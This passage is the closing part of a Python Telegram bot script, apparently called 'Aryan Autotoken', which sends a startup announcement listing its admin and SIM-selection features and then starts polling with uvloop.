            f"🔥 𝗔𝗥𝗬𝗔𝗡 𝗔𝗨𝗧𝗢𝗧𝗢𝗞𝗘𝗡 𝗩2.4 𝗢𝗡𝗟𝗜𝗡𝗘\n"
            f"@{me.username}\n"
            f"✅ All buttons fixed · Pagination\n"
            f"📶 New: Select SIM · Clear Shares · Add/Del Admin · Ban · User Info\n"
            f"Powered by {OWNER_USERNAME}",
            [ent(E_FIRE, 0)])
    except: pass
    await dp.start_polling(bot)

if __name__=="__main__":
    try:
        import uvloop; uvloop.install()
        log.info("🚀 UVLOOP ENABLED")
    except: pass
    asyncio.run(main())
